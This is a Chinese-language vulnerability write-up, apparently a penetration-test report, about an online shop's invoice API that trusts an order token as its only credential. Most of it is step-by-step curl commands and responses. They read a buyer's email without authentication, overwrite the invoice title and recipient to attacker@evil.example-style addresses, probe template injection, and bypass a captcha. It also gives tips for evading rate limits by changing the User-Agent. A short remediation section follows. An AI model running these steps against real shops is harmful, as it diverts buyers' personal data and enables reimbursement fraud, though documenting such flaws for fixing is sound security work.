# 订单 token 免鉴权创建/覆盖发票申请

## 前置条件
- 持有订单 token（订单结果页 URL `/shop/orders/{token}` 的路径段，常随分享链接/Referer/浏览器历史外泄）。
- 目标订单为含税订单（`tax_included=true`）、未关闭、未全额退款。
- 无需 Cookie、lookup_pass、购买凭证 proof、验证码。

## 步骤

1) 自建含税测试单拿 token：
```bash
curl -s -X POST 'https://<HOST>/shop/locks' -H 'Content-Type: application/json' \
  -d '{"team_id":3,"seat_kind":"short","email":"<EMAIL>"}'
curl -s -X POST 'https://<HOST>/shop/quote' -H 'Content-Type: application/json' \
  -d '{"team_id":3,"seat_kind":"short","months":1,"code":"","tax_included":true}'
curl -s -X POST 'https://<HOST>/shop/orders' -H 'Content-Type: application/json' \
  -d '{"team_id":3,"seat_kind":"short","email":"<EMAIL>","months":1,"code":"","expected_amount":"4.67","tax_included":true,"invoice":null}'
# → order_url=/shop/orders/<TOKEN>，此时 invoice=null
```

2) 零 Cookie 读发票状态（同时泄露下单邮箱）：
```bash
curl -sk 'https://<HOST>/shop/orders/<TOKEN>/invoice'
# → 200 {"success":true,"order_id":104,"order_email":"<买家邮箱>","can_request":true,"invoice":null}
```

3) 零 Cookie 创建发票草稿并指定攻击者接收邮箱：
```bash
curl -sk -X POST 'https://<HOST>/shop/orders/<TOKEN>/invoice' \
  -H 'Content-Type: application/json' \
  -d '{"title_type":"personal","title":"ATTACKER-TITLE-1","tax_no":"","email":"attacker1@evil.example"}'
# → 200 {"success":true,"order_id":104,"invoice":{"request_no":"F...","status":"draft","title":"ATTACKER-TITLE-1","email":"attacker1@evil.example","editable":true}}
```

4) 反复覆盖（request_no 不变，title/email 每次被改写）：
```bash
curl -sk -X POST 'https://<HOST>/shop/orders/<TOKEN>/invoice' \
  -H 'Content-Type: application/json' \
  -d '{"title_type":"personal","title":"ATTACKER-TITLE-2","tax_no":"","email":"attacker2@evil.example"}'
# → 200，同一 request_no，title/email 变为 ATTACKER-TITLE-2 / attacker2@evil.example
```

5) 持久化复核：
```bash
curl -sk 'https://<HOST>/shop/orders/<TOKEN>/invoice'
# → 200 title/email 与上一步一致，status=draft，editable=true
```

6) 字段边界与注入探针：
```bash
# body 加 "order_id":79,"status":"issued","invoice_no":"INV-999"
# → 仍写 token 所属订单（order_id=104），status 仍 draft，invoice_no 仍 null（白名单外字段被忽略）
# title 填 "{{7*7}}PROBE" → 原样回显，未做模板求值
```

7) 同 token 越过查单验证码进入附件命名空间：
```bash
curl -sk 'https://<HOST>/shop/invoices/<order_id>/file/1?token=<TOKEN>'
# → 404 {"detail":"没有这个文件"}（无 token 时是 403 "请先完成验证码再查单"）
```

## 判据（缺一不算成立）
- 零 Cookie POST 返回 200 + `success:true` + `request_no` + `status:draft`。
- 再次 POST 覆盖后，GET 回读字段已变、`request_no` 不变。
- 响应同时明文返回 `order_email`。
- 白名单外字段（order_id/status/invoice_no）被忽略，证明只改 token 所属订单且字段受控。
- 对照：无 token 访问附件接口 → 403 验证码拦截；带 token → 进入业务 404。

## 常见失败原因
- 订单不含税 → 400 {"detail":"这笔订单是不含税价，不提供发票"}。
- 订单已关闭/已退款 → 拒绝创建。
- token 错误/过期 → 404。
- 已正式开票（status=issued）→ `editable:false`，无法覆盖；需在付款前打。
- 请求过快触发限流 → 3–4s/次并换 UA。

## 影响
持有订单链接者可篡改他人含税订单的发票抬头、税号与**接收邮箱**；订单付款后发票 PDF（含买家 PII、金额）按攻击者邮箱投递，构成隐私外泄与报销欺诈；可反复覆盖制造对账混乱。修复：发票接口绑定下单会话或 lookup_pass/proof；接收邮箱限制为下单邮箱；草稿状态机与字段白名单服务端强校验；token 不作唯一凭据。